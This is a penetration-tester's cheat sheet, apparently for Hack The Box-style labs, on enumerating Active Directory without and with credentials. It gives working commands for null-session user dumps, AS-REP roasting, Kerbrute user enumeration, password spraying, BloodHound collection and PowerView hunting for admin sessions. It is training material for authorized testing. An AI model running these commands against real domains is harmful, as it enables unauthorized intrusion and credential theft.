---
tags: [ad, methodology]
---
# AD Enumeration

> Mapping the domain — before creds (to get one) and after (to find the path to DA). BloodHound is the centre
> of gravity.
> Related: [[AD MOC]] · [[389 - LDAP]] · [[135-139-445 - SMB]] · [[Kerberos Attacks]]

## Phase A — enumeration with NO credentials
Goal: get *any* valid domain credential.
```bash
# Identify the DC / domain (from nmap, SMB, LDAP, RDP NTLM info):
nxc smb $IP                                   # hostname, domain, OS, SMBv1, signing
enum4linux-ng -A $IP
rpcclient -U "" -N $IP -c 'enumdomusers;querydominfo;getdompwinfo'   # null-session user list
ldapsearch -x -H ldap://$IP -s base namingcontexts                   # base DN
ldapsearch -x -H ldap://$IP -b "DC=corp,DC=htb" "(objectClass=person)" sAMAccountName description
```
- **Null/guest sessions** may dump the user list and password policy. → [[135-139-445 - SMB]] · [[389 - LDAP]]
- **AS-REP roast without creds** — if you have a username list, users with pre-auth disabled give crackable
  hashes *unauthenticated*:
  ```bash
  impacket-GetNPUsers corp.htb/ -no-pass -usersfile users.txt -dc-ip $IP
  ```
  → [[Kerberos Attacks]]
- Build a **user list** from: RID cycling, LDAP, SMTP/Kerbrute, web pages, PDF metadata.
  ```bash
  nxc smb $IP -u guest -p '' --rid-brute
  kerbrute userenum -d corp.htb --dc $IP users.txt      # valid users via Kerberos pre-auth (fast, no lockout)
  ```
- Then **password-spray** cautiously (check `--pass-pol` first). → [[Password Attacks MOC]]

## Phase B — enumeration WITH a credential
The moment you have one domain cred, collect everything and load BloodHound.
```bash
# Validate the cred and see where it's admin:
nxc smb <dc_ip> -u user -p pass                       # and against every host
nxc smb <subnet> -u user -p pass                      # sweep — "Pwn3d!" = local admin there

# Broad LDAP dumps:
nxc ldap <dc> -u user -p pass --users --groups --password-not-required --trusted-for-delegation
ldapdomaindump -u 'corp.htb\user' -p pass <dc>        # HTML/JSON dump of the directory
```

## BloodHound (do this ASAP — it's the map)
BloodHound ingests LDAP + session data and *graphs* attack paths ("who can reach Domain Admin").
```bash
# Collect from Linux (remote):
bloodhound-python -u user -p pass -d corp.htb -ns <dc_ip> -c all --zip
# Or on-host with SharpHound:
SharpHound.exe -c All            # (or .ps1: Invoke-BloodHound -CollectionMethod All)
```
Then import the zip into the BloodHound GUI and run built-in queries:
- **"Shortest Paths to Domain Admins"** — your primary objective.
- **"Find Principals with DCSync Rights"**, **"Kerberoastable accounts"**, **"AS-REP roastable"**.
- Mark owned nodes; BloodHound recalculates reachable targets.

Read the **edges** — each is an abuse: `MemberOf`, `AdminTo`, `GenericAll`, `WriteDACL`, `ForceChangePassword`,
`AddMember`, `AllowedToDelegate`. → [[AD PrivEsc and Domain Dominance]]

## Manual enum with PowerView (on a Windows shell)
```powershell
Import-Module .\PowerView.ps1
Get-NetDomain; Get-NetDomainController
Get-NetUser | select samaccountname,description
Get-NetGroup "Domain Admins" | select member
Get-NetComputer | select name,operatingsystem
Get-NetUser -SPN | select samaccountname,serviceprincipalname     # Kerberoastable
Find-LocalAdminAccess                                             # where am I local admin?
Invoke-ShareFinder; Invoke-UserHunter                             # shares & where admins are logged in
```

## What you're hunting for
- **User/computer lists** (for spraying/roasting).
- **Group memberships** (who's DA; nested groups).
- **Descriptions/notes** with passwords (admins do this).
- **SPNs** (Kerberoast) and **no-preauth** users (AS-REP). → [[Kerberos Attacks]]
- **ACL edges** (GenericAll/WriteDACL) = escalation. → [[AD PrivEsc and Domain Dominance]]
- **Sessions** — where privileged users are logged in (steal their creds there).
- **Trusts** — other domains you can pivot into.

## Pitfalls  #rabbit-hole
- Not running BloodHound early — you'll waste time guessing paths that the graph hands you.
- Clock skew → Kerberos tools fail (`KRB_AP_ERR_SKEW`). `sudo ntpdate <dc>` / `rdate -n <dc>`.
- Spraying before reading lockout policy → locked accounts. Always `--pass-pol` first.
- Forgetting to sweep the *whole subnet* with a new cred to find where it's local admin.
